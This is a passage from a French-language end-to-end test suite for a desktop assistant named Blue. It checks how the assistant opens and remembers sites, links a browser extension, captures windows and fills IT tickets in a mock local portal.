      + '<button type="button" id="enr">Enregistrer Et Fermer</button>';
    const g = id => document.getElementById(id);
    /* le modèle ne suit que les vrais événements de saisie, comme une application d'une seule page */
    g('sujet').addEventListener('input', e => { portail.sujet = e.target.value; });
    g('desc').addEventListener('input', e => { portail.description = e.target.innerText; });
    g('impactF').addEventListener('click', () => ouvrirListe(g('impact'), NIVEAUX, v => { g('impact').value = v; portail.impact = v; }));
    g('urgence').addEventListener('click', () => ouvrirListe(g('urgence'), NIVEAUX, v => { g('urgence').querySelector('.k-input').textContent = v; portail.urgence = v; }));
    let t = 0; g('cat').addEventListener('input', e => { clearTimeout(t); const q = e.target.value.toLowerCase(); t = setTimeout(() => { const l = CATEGORIES.filter(c => c.toLowerCase().includes(q)); if (q && l.length) ouvrirListe(g('cat'), l, v => { g('cat').value = v.split(' > ').pop(); portail.categorie = v; }); else fermer(); }, 250); });
    g('enr').addEventListener('click', () => { portail.enregistre++; });
  }, 500);
}
document.getElementById('tMat').addEventListener('click', () => nouveau('materiel'));
document.getElementById('tLog').addEventListener('click', () => nouveau('logiciel'));
</script>`;
      const portailS = http.createServer((rq, rs) => { rs.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' }); rs.end(rq.url.startsWith('/wm') ? PORTAIL : '<!doctype html><meta charset="utf-8"><title>Autre page</title><p>Rien ici.</p>'); });
      await new Promise(ok => portailS.listen(0, '127.0.0.1', ok));
      const urlP = 'http://127.0.0.1:' + portailS.address().port + '/wm/', extT = path.join(__dirname, '..', 'navigateur');
      const blueJson = () => JSON.parse(fs.readFileSync(path.join(donnees, 'blue.json'), 'utf8'));
      /* la réponse suivante, écrite en entier (`ms` : une carte qui ouvre un portail prend son temps) */
      const suivante = async (n, ms) => { await page.waitForFunction(n => document.querySelectorAll('#blueIle .blue-rep').length > n && !document.getElementById('blueQ').disabled, n, { timeout: ms || 10000 }).catch(() => {}); await attendre(500); await page.waitForFunction(() => !window.blue.ile.engine.parle && !document.getElementById('blueQ').disabled, null, { polling: 100, timeout: 15000 }).catch(() => {}); return page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || ''); };
      const nReps = () => page.evaluate(() => document.querySelectorAll('#blueIle .blue-rep').length);
      /* les boutons d'un choix (la dernière réponse), et le clic sur l'un d'eux */
      const options = () => page.evaluate(() => [...([...document.querySelectorAll('#blueIle .blue-rep')].pop() || document).querySelectorAll('[data-choix]')].map(b => b.textContent));
      const choisirO = async re => { const n = await nReps(); const fait = await page.evaluate(s => { const b = [...([...document.querySelectorAll('#blueIle .blue-rep')].pop() || document).querySelectorAll('[data-choix]')].find(x => !x.disabled && new RegExp(s).test(x.textContent)); if (b) b.click(); return !!b; }, re.source); return fait ? suivante(n) : ''; };
      const lignesCarte = () => page.evaluate(() => [...([...document.querySelectorAll('#blueIle .blue-carte')].pop() || document).querySelectorAll('.blue-coche')].map(x => x.textContent));
      let ctxT = null;
      try {
        /* sans IA (le cœur ne la sonde qu'une fois : la page se recharge sur ces réglages) */
        const recharger = async () => { await Promise.all([page.waitForEvent('load'), app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows().find(w => /page\.html/.test(w.webContents.getURL())).webContents.reload())]); await page.waitForFunction(() => window.blue && document.getElementById('blueIle'), null, { timeout: 15000 }); await page.evaluate(() => { window.blue.nouvelle(); window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(500); };
        reglage({ ia: null }); await recharger();
        /* 1. un site qu'il ne connaît pas, sans navigateur relié : il demande l'adresse, puis la retient (une carte) */
        try { fs.unlinkSync(path.join(donnees, 'navigateur.json')); } catch (e) { }
        await page.evaluate(() => window.bureau.navigateur.oublier().catch(() => {}));
        r = await dire('Ouvre Zentrale'); const demande = r, gestesD = await page.evaluate(() => [...([...document.querySelectorAll('#blueIle .blue-rep')].pop() || document).querySelectorAll('.blue-go')].map(b => b.textContent));
        r = await dire('C\'est ' + urlP + ' je crois.'); const carteZ = r, lignesZ = await lignesCarte(), avantCarte = (blueJson().destinations || []).length;
        r = await confirmer(); const apresZ = r, destZ = (blueJson().destinations || []).find(d => d.libelle === 'Zentrale'), parSys = await app.evaluate(() => ((global.blueEtat.navigateur || {}).systeme || []).slice());
        const nOuv = await app.evaluate(() => global.blueEtat.ouverts.length);
        r = await dire('Ouvre Zentrale'); const connue = r, ouvertsZ = (await app.evaluate(() => global.blueEtat.ouverts.slice())).slice(nOuv);
        r = await dire('Mes sites'); const mesSites = r;
        r = await dire('Oublie le site Zentrale'); const carteO = r; r = await confirmer(); const oublie = r, resteZ = (blueJson().destinations || []).some(d => d.libelle === 'Zentrale');
        const annuleO = await cliquerAnnuler(), revenuZ = (blueJson().destinations || []).some(d => d.libelle === 'Zentrale');
        r = await dire('Ouvre le logiciel Photoplus'); const appli = r;
        chk(/Je ne connais pas encore « Zentrale »/.test(demande) && /collez son adresse ici/.test(demande) && gestesD.some(g => /Relier mon navigateur/.test(g)) && /J'ouvre 127\.0\.0\.1:\d+\/wm, et je retiens que c'est « Zentrale » \?/.test(carteZ) && lignesZ.length === 2 && avantCarte === 1
          && !!destZ && destZ.cible === urlP && parSys.includes(urlP) && /Je retiens « Zentrale »/.test(apresZ) && /^J'ouvre Zentrale\./.test(connue) && ouvertsZ.join() === urlP
          && /Zentrale : 127\.0\.0\.1:\d+\/wm/.test(mesSites) && /Messagerie : messagerie\.exemple/.test(mesSites) && /J'oublie le site « Zentrale » \?/.test(carteO) && /j'ai oublié « Zentrale »/.test(oublie) && !resteZ && /Annuler/.test(annuleO || '') && revenuZ
          && /applications permises/.test(appli),
          '« ouvre Zentrale », un site qu\'il ne connaît pas : il le dit et demande son adresse (rien n\'est ouvert ni écrit) ; l\'adresse collée, une carte l\'ouvre et la retient dans les réglages ; ensuite « ouvre Zentrale » suffit ; « mes sites » le liste, « oublie le site Zentrale » le retire après sa carte, « Annuler » le rend ; « ouvre le logiciel … » parle des applications',
          { demande: demande.slice(0, 260), gestesD, carteZ: carteZ.slice(0, 140), lignesZ, avantCarte, destZ, parSys, apresZ: apresZ.slice(0, 160), connue, ouvertsZ, mesSites: mesSites.slice(0, 200), carteO, oublie, resteZ, annuleO, revenuZ, appli: appli.slice(0, 120) });

        /* 1 quater. (son essai de la nuit du 02/12/2026 : la carte disait « Relié. » avant « je ne vois pas encore
           l'extension » ; chargée plus tard, l'extension restait muette ; « Relier mon navigateur » sous « ouvre X » oubliait
           X) : la carte dit « Pas encore relié. » ; le geste sous « ouvre Zentrale » porte la demande à refaire ; « ouvre le
           dossier de l'extension » ouvre aussi les dix minutes où elle se relie seule ; l'extension qui se présente plus tard,
           Blue propose de la relier, avec la demande à refaire */
        const gesteDQ = await page.evaluate(() => { const r = [...document.querySelectorAll('#blueIle .blue-rep')].find(x => /Je ne connais pas encore « Zentrale »/.test(x.textContent)); const b = r && [...r.querySelectorAll('.blue-go')].find(x => /Relier/.test(x.textContent)); return b ? b.dataset.demander || '' : ''; });
        r = await dire('Relie mon navigateur, pour refaire « ouvre Zentrale »'); const nQ = await nReps(); await page.evaluate(() => { const b = document.querySelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]'); if (b) b.click(); });
        await page.waitForFunction(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => /dans lequel \?/.test(x.textContent) && x.querySelector('[data-choix]')) && !window.blue.ile.engine.parle, nQ, { timeout: 20000, polling: 200 }).catch(() => {});
        const piedQ = await page.evaluate(() => { const m = [...document.querySelectorAll('#blueIle .blue-carte .blue-carte-m')].pop(); return m ? m.textContent + '|' + (m.dataset.etat || '') : ''; });
        await page.evaluate(() => window.bureau.navigateur.oublier().catch(() => {}));
        r = await dire('Ouvre le dossier de l\'extension du navigateur'); const dossierQ = r, attenteQ = await page.evaluate(async () => { try { return !!(await window.bureau.navigateur.etat()).attente; } catch (e) { return 'erreur'; } });
        const nP = await nReps();
        await app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows().find(w => /page\.html/.test(w.webContents.getURL())).webContents.send('navigateur', { propose: true }));
        await page.waitForFunction(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => /vient de se présenter/.test(x.textContent) && x.querySelector('.blue-go')), nP, { timeout: 15000, polling: 200 }).catch(() => {});
        const propQ = await page.evaluate(n => { const r = [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).find(x => /vient de se présenter/.test(x.textContent)); return r ? [r.textContent.replace(/\s+/g, ' ').trim(), [...r.querySelectorAll('.blue-go')].map(b => b.dataset.demander || '').join('|')] : null; }, nP);
        await page.evaluate(() => window.bureau.navigateur.oublier().catch(() => {}));
        chk(gesteDQ === 'Relie mon navigateur, pour refaire « ouvre Zentrale »' && piedQ === 'Pas encore relié.|neutre' && /^J'ouvre le dossier de l'extension\./.test(dossierQ) && /1\. Activez le « Mode développeur »/.test(dossierQ) && /dans les dix minutes/.test(dossierQ) && attenteQ === true
          && !!propQ && /L'extension de Blue vient de se présenter dans votre navigateur\. Je la relie à Blue \?/.test(propQ[0]) && propQ[1] === 'Relie mon navigateur, pour refaire « ouvre Zentrale »',
          'relier, la suite de son essai : la carte dit « Pas encore relié. » quand l\'extension n\'est pas là ; « Relier mon navigateur » sous « ouvre Zentrale » garde la demande à refaire ; « ouvre le dossier de l\'extension » dit les trois gestes et ouvre les dix minutes où elle se relie seule ; l\'extension qui se présente plus tard, Blue propose de la relier, la demande à refaire avec',
          { gesteDQ, piedQ, dossierQ: dossierQ.slice(0, 200), attenteQ, propQ });

        /* 1 ter. relier quand l'extension n'est pas encore installée (le propriétaire, 02/12/2026 : « il faut simplifier le
           reliement des navigateurs ») : la carte « Relier », puis « dans lequel ? » ; Chrome choisi, Blue ouvre sa page des
           extensions et copie le chemin de l'extension ; il reste trois gestes, un par ligne ; Firefox, le chemin de son
           manifeste et un code */
        r = await dire('Relie mon navigateur'); const nR = await nReps(); await page.evaluate(() => { const b = document.querySelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]'); if (b) b.click(); });
        /* (les boutons d'un choix se posent une demi-seconde après la fin de l'écriture) */
        await page.waitForFunction(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => /dans lequel \?/.test(x.textContent) && x.querySelector('[data-choix]')) && !window.blue.ile.engine.parle, nR, { timeout: 20000, polling: 200 }).catch(() => {});
        const quelNav = await page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || ''), optNav = await options();
        r = await choisirO(/^Chrome$/); const etapesC = r, copieC = await app.evaluate(() => global.blueEtat.copie || '');
        r = await dire('Installe l\'extension dans Firefox'); const etapesF = r, copieF = await app.evaluate(() => global.blueEtat.copie || '');
        const installe = await app.evaluate(() => (global.blueEtat.navigateur || {}).installe || []);
        await page.evaluate(() => window.bureau.navigateur.oublier().catch(() => {}));
        const dossierExt = fs.realpathSync(path.join(__dirname, '..', 'navigateur'));
        chk(/Je l'y installe avec vous : dans lequel \?/.test(quelNav) && optNav.join('|') === 'Chrome|Edge|Firefox'
          && /^J'ouvre Google Chrome sur sa page des extensions, et j'ai copié le chemin de l'extension\. Trois gestes :\n1\. Activez le « Mode développeur »\.\n2\. Cliquez « Charger l'extension non empaquetée »\.\n3\. Collez le chemin \(Ctrl\+V\)/.test(etapesC) && fs.realpathSync(copieC || '.') === dossierExt
          && /^J'ouvre Firefox sur sa page des extensions, et j'ai copié le chemin de son fichier\./.test(etapesF) && /entrez ce code : \d{3} \d{3}\./.test(etapesF) && /manifest\.json$/.test(copieF)
          && JSON.stringify(installe) === JSON.stringify([['chrome', 'chrome://extensions/'], ['firefox', 'about:debugging#/runtime/this-firefox']]),
          'relier quand l\'extension n\'est pas installée : après « Relier », il demande dans quel navigateur l\'installer ; Chrome choisi, il ouvre sa page des extensions et copie le chemin de l\'extension, puis dit les trois gestes, un par ligne ; « installe l\'extension dans Firefox » : sa page, le chemin du manifeste et un code',
          { quelNav: quelNav.slice(0, 160), optNav, etapesC: etapesC.slice(0, 320), copieC, etapesF: etapesF.slice(0, 260), copieF, installe });

        /* 1 bis. la mémoire du dernier site (son essai du soir : YouTube ouvert, puis « cherche GTA6 », pris pour un fichier) :
           « cherche … » sans dire où se fait sur le site qu'il vient d'ouvrir ; ce qui se cherche sur le poste y reste */
        await page.evaluate(() => { window.__routesM = []; document.addEventListener('blue:route', e => window.__routesM.push([e.detail.question, e.detail.outil])); });
        const sysM = await app.evaluate(() => global.blueEtat.navigateur.systeme.length);
        r = await dire('Cherche GTA6'); const avantYT = r;
        r = await dire('Ouvre YouTube'); r = await dire('cherche GTA6'); const apresYT = r, gestesM = await page.evaluate(() => [...([...document.querySelectorAll('#blueIle .blue-rep')].pop() || document).querySelectorAll('.blue-go')].map(b => b.textContent));
        r = await dire('cherche GTA6 sur youtube dans la fenêtre ouverte'); const memeFen = r;
        r = await dire('cherche le dossier Archives'); const dossierM = r;
        /* une nouvelle discussion l'oublie */
        await page.evaluate(() => { window.blue.nouvelle(); window.blue.ouvrir(); }); await attendre(300);
        r = await dire('cherche GTA6'); const neuveM = r;
        const ouvertsM = await app.evaluate((e, n) => global.blueEtat.navigateur.systeme.slice(n), sysM), routesM = await page.evaluate(() => window.__routesM);
        chk(/Je ne trouve « GTA6 »/.test(avantYT) && /^Je cherche « GTA6 » sur YouTube, que je viens d'ouvrir/.test(apresYT) && /relié, je chercherais dans celui qui est ouvert/.test(apresYT) && gestesM.some(g => /Relier mon navigateur/.test(g)) && gestesM.some(g => /Chercher plutôt dans mes fichiers/.test(g))
          && /^J'ouvre YouTube sur « GTA6 »/.test(memeFen) && ouvertsM.join() === 'https://www.youtube.com/,https://www.youtube.com/results?search_query=GTA6,https://www.youtube.com/results?search_query=GTA6'
          && !/YouTube/.test(dossierM) && /Je ne trouve « GTA6 »/.test(neuveM) && (routesM.find(x => x[0] === 'cherche GTA6') || [])[1] === 'navigateur' && (routesM.find(x => x[0] === 'Cherche GTA6') || [])[1] === 'trouver' && (routesM.find(x => x[0] === 'cherche le dossier Archives') || [])[1] === 'trouver',
          'la mémoire du dernier site : « cherche GTA6 » cherche dans les fichiers tant qu\'aucun site n\'est ouvert ; YouTube ouvert, la même phrase y cherche, le dit, et offre de chercher plutôt dans les fichiers ; « … dans la fenêtre ouverte » ne cache plus le site ; « cherche le dossier … » reste au poste ; une nouvelle discussion l\'oublie ; sans navigateur relié, il dit pourquoi un autre onglet s\'ouvre',
          { neuveM: neuveM.slice(0, 60), avantYT: avantYT.slice(0, 80), apresYT: apresYT.slice(0, 260), gestesM, memeFen: memeFen.slice(0, 120), dossierM: dossierM.slice(0, 80), ouvertsM, routesM });

        /* 1 ter. ce qu'on cherche, sans ce qui l'annonce ; la musique ; « sur youtube » seul ; le site d'abord (son essai de la
           nuit du 02/12/2026 : « cherche moi un contenu sur les IA et AGI » cherchait « un contenu sur … », « lance une music
           de … plutot » allait aux sites inconnus, puis « sur youtube » et « youtube … » n'étaient pris par rien) */
        const sysC = await app.evaluate(() => global.blueEtat.navigateur.systeme.length);
        r = await dire('Ouvre YouTube'); r = await dire('cherche moi un contenu sur les  IA et AGI'); const contenuC = r;
        r = await dire('lance une music de Lumo plutot'); const musiqueC = r;
        r = await dire('sur youtube'); const surYT = r;
        r = await dire('et sur google ?'); const surG = r;
        r = await dire('youtube Lumo one in a million'); const dabordC = r;
        const nSysC = await app.evaluate(() => global.blueEtat.navigateur.systeme.length);
        r = await dire('youtube ne marche pas'); const panneC = r;
        r = await dire('trouve la vidéo de la réunion'); const videoC = r;
        const ouvertsC = await app.evaluate((e, n) => global.blueEtat.navigateur.systeme.slice(n), sysC), apresC = await app.evaluate(() => global.blueEtat.navigateur.systeme.length);
        chk(/^Je cherche « les IA et AGI » sur YouTube, que je viens d'ouvrir/.test(contenuC) && /^J'ouvre YouTube sur « Lumo »/.test(musiqueC) && /^J'ouvre YouTube sur « Lumo »/.test(surYT) && /^J'ouvre Google sur « Lumo »/.test(surG) && /^J'ouvre YouTube sur « Lumo one in a million »/.test(dabordC)
          && ouvertsC.join() === ['https://www.youtube.com/', 'https://www.youtube.com/results?search_query=les%20IA%20et%20AGI', 'https://www.youtube.com/results?search_query=Lumo', 'https://www.youtube.com/results?search_query=Lumo', 'https://www.google.com/search?q=Lumo', 'https://www.youtube.com/results?search_query=Lumo%20one%20in%20a%20million'].join()
          && apresC === nSysC && !/YouTube/.test(panneC) && !/YouTube/.test(videoC),
          'ce qu\'on cherche sur un site, sans ce qui l\'annonce : « cherche moi un contenu sur les IA et AGI » cherche « les IA et AGI » ; « lance une music de Lumo plutot » cherche Lumo sur YouTube ; « sur youtube » seul refait la demande d\'avant sur YouTube, « et sur google ? » sur Google ; « youtube Lumo one in a million » y cherche ; « youtube ne marche pas » et « trouve la vidéo de la réunion » n\'ouvrent rien',
          { contenuC: contenuC.slice(0, 90), musiqueC: musiqueC.slice(0, 70), surYT: surYT.slice(0, 70), surG: surG.slice(0, 70), dabordC: dabordC.slice(0, 80), panneC: panneC.slice(0, 80), videoC: videoC.slice(0, 80), ouvertsC });

        /* 2. la capture d'une seule fenêtre : par son titre ; plusieurs ou aucune, il demande laquelle */
        const PNG1 = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==';
        await app.evaluate((e, png) => { global.blueEtat.fenetresSimulees = [{ id: 'window:11:0', nom: 'Document1 - Word', image: png }, { id: 'window:12:0', nom: 'Budget 2026.xlsx - Excel', image: png }, { id: 'window:13:0', nom: 'Rapport annuel - Word', image: png }, { id: 'window:14:0', nom: 'Réduite', image: '' }]; }, PNG1);
        const capDir = path.join(docs, 'Captures'), captures = () => fs.existsSync(capDir) ? fs.readdirSync(capDir).sort() : [];
        const avantCap = captures();
        r = await dire('Fais une capture d\'écran de la fenêtre Excel'); const carteX = r; r = await confirmer(); const faitX = r, apresX = captures().filter(f => !avantCap.includes(f));
        r = await dire('Capture la fenêtre de Word'); const lesquelles = r, optW = await options(); r = await choisirO(/Rapport annuel/); const carteW = r; r = await confirmer(); const apresW = captures().filter(f => !avantCap.includes(f));
        r = await dire('Capture cette fenêtre'); const quelle = r, optT = await options();
        r = await dire('Capture la fenêtre Photoshop'); const absente = r, optA = await options();
        r = await dire('Capture la fenêtre Réduite'); r = await confirmer(); const reduite = r;
        r = await dire('Capture l\'écran'); const ecranEntier = r;
        const png = apresX[0] ? fs.readFileSync(path.join(capDir, apresX[0])) : Buffer.alloc(0);
        await app.evaluate(() => { global.blueEtat.fenetresSimulees = null; });
        chk(/Je capture la fenêtre « Budget 2026\.xlsx - Excel », elle seule/.test(carteX) && /C'est fait : « Capture .* - Budget 2026\.xlsx - Excel\.png » est dans « Captures »/.test(faitX) && apresX.length === 1 && png.slice(1, 4).toString() === 'PNG'
          && /Plusieurs fenêtres répondent à « word »\. Laquelle \?/.test(lesquelles) && optW.join('|') === 'Document1 - Word|Rapport annuel - Word|Tout l\'écran' && /Je capture la fenêtre « Rapport annuel - Word »/.test(carteW) && apresW.some(f => /Rapport annuel - Word\.png$/.test(f))
          && /^Quelle fenêtre \?/.test(quelle) && optT.length === 5 && /Je ne vois pas de fenêtre « photoshop »\. Laquelle voulez-vous \?/.test(absente) && optA.length === 5
          && /Ce n'a pas été fait : cette fenêtre ne se laisse pas capturer/.test(reduite) && /Je capture votre écran, tout entier/.test(ecranEntier),
          '« fais une capture d\'écran de la fenêtre Excel » : une carte qui nomme la fenêtre trouvée par son titre, puis son image seule dans « Captures » ; « la fenêtre de Word », quand deux y répondent : il demande laquelle ; « cette fenêtre » ou une fenêtre qu\'il ne voit pas : il propose celles qui sont ouvertes, ou tout l\'écran ; une fenêtre réduite est dite ; « capture l\'écran » reste tout l\'écran',
          { carteX: carteX.slice(0, 120), faitX: faitX.slice(0, 140), apresX, lesquelles, optW, carteW: carteW.slice(0, 100), apresW, quelle, optT, absente, optA, reduite: reduite.slice(0, 140), ecranEntier: ecranEntier.slice(0, 60) });

        /* 3. un ticket, sans navigateur relié : les questions, la carte, puis le ticket copié et le portail ouvert par le système */
        const TICKETS = { nom: 'Servix24', url: urlP, boutons: { Logiciel: 'Ticket Logiciel', 'Matériel': 'Ticket Matériel' }, telephone: '01 23 45 67 89',
          categories: [{ chemin: 'Informatique > Logiciel > Messagerie', mots: 'outlook mail courriel messagerie' }, { chemin: 'Informatique > Logiciel > Bureautique', mots: 'word excel powerpoint' }, { chemin: 'Informatique > Matériel > Imprimante', mots: 'imprimante impression imprimer scanner' }, 'Informatique > Réseau > Wifi'] };
        reglage({ ia: null, tickets: TICKETS });
        r = await dire('Crée un ticket : Outlook ne s\'ouvre plus depuis ce matin'); const qCat = r, optCat = await options();
        r = await dire('oui'); const qErr = r;
        r = await dire('non'); const qEssais = r;
        r = await dire('J\'ai redémarré le poste'); const qImpact = r, optImp = await options();
        r = await choisirO(/^Élevé$/); const qUrg = r;
        r = await dire('moyen'); const carteT = r, lignesT = await lignesCarte();
        const nSys = (await app.evaluate(() => ((global.blueEtat.navigateur || {}).systeme || []).length));
        r = await confirmer(); const sansNav = r, copie = await app.evaluate(() => String(global.blueEtat.copie || '')), sysT = (await app.evaluate(() => ((global.blueEtat.navigateur || {}).systeme || []).slice())).slice(nSys);
        /* « annule » au milieu des questions abandonne ; un problème sans description se fait d'abord décrire */
        r = await dire('Signale un problème d\'imprimante au deuxième étage'); const qCat2 = r; r = await dire('annule'); const abandon = r;
        r = await dire('Crée un ticket'); const qObjet = r; r = await dire('Le wifi de la salle de réunion ne marche plus'); const qCat3 = r; r = await dire('laisse tomber'); const abandon2 = r;
        r = await dire('Remplis le ticket'); const reprise = r;
        chk(/Je propose la catégorie « Logiciel > Messagerie »\. C'est bien cela \?/.test(qCat) && optCat[0] === 'Oui' && optCat[optCat.length - 1] === 'Une autre' && /Y a-t-il un message d'erreur \?/.test(qErr) && /Qu'avez-vous déjà essayé \?/.test(qEssais)
          && /Quel est l'impact/.test(qImpact) && optImp.join('|') === 'Faible|Moyen|Élevé' && /Et l'urgence/.test(qUrg) && /Je prépare ce ticket dans Servix24 \?/.test(carteT) && /Je ne l'enregistre pas/.test(carteT)
          && lignesT.length === 5 && /Sujet.*Outlook ne s'ouvre plus depuis ce matin/.test(lignesT[0]) && /Catégorie.*Informatique > Logiciel > Messagerie/.test(lignesT[1]) && /Impact.*Élevé/.test(lignesT[2]) && /Urgence.*Moyen/.test(lignesT[3]) && /Message d'erreur : aucun\..*Déjà essayé : J'ai redémarré le poste\..*Poste : /.test(lignesT[4])
          && /votre navigateur n'est pas relié/.test(sansNav) && /le ticket est copié/.test(sansNav) && /^Sujet : Outlook ne s'ouvre plus depuis ce matin\nCatégorie : Informatique > Logiciel > Messagerie\nImpact : Élevé\nUrgence : Moyen\n\nOutlook ne s'ouvre plus depuis ce matin\.\nMessage d'erreur : aucun\.\nDéjà essayé : J'ai redémarré le poste\.\nPoste : /.test(copie) && sysT.join() === urlP
          && /Je propose la catégorie « Matériel > Imprimante »/.test(qCat2) && /j'abandonne ce ticket/.test(abandon) && /Quel est le problème \? Décrivez-le en une phrase\./.test(qObjet) && /Je propose la catégorie « Réseau > Wifi »/.test(qCat3) && /j'abandonne ce ticket/.test(abandon2)
          && /Je remplis le formulaire ouvert/.test(reprise),
          '« crée un ticket : … » : il propose la catégorie d\'après les mots de la demande et la fait confirmer, demande le message d\'erreur (« non » est une réponse), ce qui a été essayé, l\'impact et l\'urgence (un bouton ou le mot tapé), puis montre le ticket sur une carte ; sans navigateur relié, il le copie et ouvre le portail par le système ; « annule » abandonne ; « crée un ticket » seul fait d\'abord décrire le problème',
          { qCat, optCat, qErr, qEssais, qImpact, optImp, qUrg, carteT: carteT.slice(0, 200), lignesT, sansNav: sansNav.slice(0, 220), copie, sysT, qCat2, abandon, qObjet, qCat3, abandon2, reprise: reprise.slice(0, 80) });

        /* 4. le navigateur relié (un vrai Chromium, l'extension) : le site retrouvé par son nom dicté de travers, puis le ticket rempli dans le portail */
        ctxT = await pw.chromium.launchPersistentContext(fs.mkdtempSync(path.join(os.tmpdir(), 'blue-chromium-')), { headless: false, args: ['--disable-extensions-except=' + extT, '--load-extension=' + extT, '--no-first-run'] });
        ctxT.setDefaultTimeout(10000);
        let swT = ctxT.serviceWorkers()[0]; if (!swT) swT = await ctxT.waitForEvent('serviceworker', { timeout: 15000 });
        const idT = new URL(swT.url()).host;
        /* relié d'un « Relier » validé dans Blue : l'extension s'y présente seule (son port, réglé pour l'essai) */
        const fenT = await ctxT.newPage(); await fenT.goto('chrome-extension://' + idT + '/appairage.html');
        await fenT.evaluate(p => chrome.storage.local.set({ port: p }), PORT_NAV);
        r = await dire('Relie mon navigateur'); r = await confirmer();
        const relieT = await page.waitForFunction(() => window.bureau.navigateur.etat().then(e => e.relie), null, { timeout: 15000, polling: 200 }).then(() => true, () => false);
        await fenT.close();
        /* le portail, visité puis fermé : il est dans l'historique ; un autre onglet reste ouvert */
        const visite = await ctxT.newPage(); await visite.goto(urlP + '?session=secret-de-session#/accueil'); await attendre(600); await visite.goto(urlP.replace('/wm/', '/autre')); await attendre(300);
        reglage({ ia: null });
        r = await dire('Ouvre servis 24'); const carteS = r, lignesS = await lignesCarte();
        r = await confirmer(); await attendre(800);
        const ongletsS = ctxT.pages().map(x => x.url()), destS = (blueJson().destinations || []).find(d => /^Servis 24$/.test(d.libelle));
        r = await dire('Ouvre servis 24'); const encore = r; await attendre(600); const ongletsS2 = ctxT.pages().map(x => x.url());
        const recusS = await app.evaluate(() => ((global.blueEtat.navigateur || {}).recus || []).join('\n'));
        chk(relieT && /J'ouvre 127\.0\.0\.1:\d+\/wm, et je retiens que c'est « Servis 24 » \?/.test(carteS) && /Servix24 Self Service Portal/.test(lignesS[0] || '') && !!destS && destS.cible === urlP && ongletsS.filter(u => u === urlP).length === 1
          && /^J'ouvre Servis 24\./.test(encore) && ongletsS2.filter(u => u.split('#')[0] === urlP).length === 1 && ongletsS2.length === ongletsS.length && !/secret-de-session/.test(recusS) && !/Autre page/.test(recusS.split('\n').filter(l => /"pages"/.test(l)).join('\n')),
          'le navigateur relié, « ouvre servis 24 » (le nom dicté de travers d\'un site jamais dit à Blue) : il le retrouve dans l\'historique, montre son titre et son adresse sur une carte, l\'ouvre et le retient ; la fois suivante, l\'onglet déjà ouvert revient au lieu d\'un deuxième ; les paramètres de l\'adresse visitée ne viennent pas à Blue',
          { relieT, carteS: carteS.slice(0, 140), lignesS, destS, ongletsS, encore, ongletsS2, secret: /secret-de-session/.test(recusS) });

        /* le portail de tickets pas encore réglé : ses sites retenus d'abord, au lieu de lui faire coller l'adresse (son essai de la
           nuit du 02/12/2026 : il venait de retenir son portail par « ouvre … », et le ticket demandait l'adresse) */
        r = await dire('Crée moi un ticket pour une demande de licence Office pour un collègue'); const qPortail = r;
        await page.waitForFunction(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || document).querySelector('[data-choix]'), null, { timeout: 4000, polling: 100 }).catch(() => {});
        const optPortail = await options();
        r = await choisirO(/^Servis 24$/); const carteP = r, lignesP = await lignesCarte();
        r = await confirmer(); const apresP = r, ticketsP = blueJson().tickets || {};
        r = await dire('annule'); const abandonP = r;
        chk(/Je ne connais pas encore votre portail de tickets\. Est-ce l'un de vos sites \?/.test(qPortail) && optPortail[0] === 'Servis 24' && optPortail.includes('Messagerie') && optPortail[optPortail.length - 1] === 'Une autre adresse' && !/Collez/.test(qPortail)
          && /Je retiens ce portail pour vos tickets \?/.test(carteP) && /Servis 24/.test(lignesP[0] || '') && ticketsP.url === urlP && ticketsP.nom === 'Servis 24' && !/Collez/.test(apresP) && /j'abandonne ce ticket/.test(abandonP),
          'le ticket sans portail réglé : il propose ses sites retenus, le dernier retenu d\'abord (« Servis 24 »), et « Une autre adresse », au lieu de lui faire coller son adresse ; choisi, une carte le retient pour les tickets, puis les questions du ticket viennent',
          { qPortail: qPortail.slice(0, 160), optPortail, carteP: carteP.slice(0, 120), lignesP, apresP: apresP.slice(0, 160), ticketsP, abandonP: abandonP.slice(0, 80) });

        reglage({ ia: null, tickets: TICKETS });
        r = await dire('J\'ai un souci avec Outlook qui ne s\'ouvre plus depuis ce matin, crée un ticket'); r = await dire('oui');
        r = await dire('Erreur 0x800 : impossible d\'ouvrir la fenêtre'); r = await dire('rien'); r = await dire('élevé'); r = await choisirO(/^Faible$/);
        const lignesT2 = await lignesCarte(); let n0 = await nReps();
        await page.evaluate(() => { const b = [...document.querySelectorAll('#blueIle .blue-carte [data-ok]')].pop(); if (b) b.click(); });
        await page.waitForFunction(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => /C'est prêt dans|ne vois pas le formulaire|Ce n'a pas été fait/.test(x.textContent)) && !document.getElementById('blueQ').disabled && !window.blue.ile.engine.parle, n0, { timeout: 45000, polling: 200 }).catch(() => {});
        const pret = await page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || '');
        const portailP = ctxT.pages().filter(x => x.url().split('#')[0] === urlP).pop(), etatP = portailP ? await portailP.evaluate(() => Object.assign({}, window.portail, { sujetVu: (document.getElementById('sujet') || {}).value, urgenceVue: ((document.querySelector('#urgence .k-input') || {}).textContent), catVue: (document.getElementById('cat') || {}).value, util: (document.getElementById('util') || {}).value })) : null;
        const annuleT = await cliquerAnnuler(); await attendre(600);
        const apresAnnule = portailP ? await portailP.evaluate(() => ({ sujet: window.portail.sujet, enregistre: window.portail.enregistre })) : null;
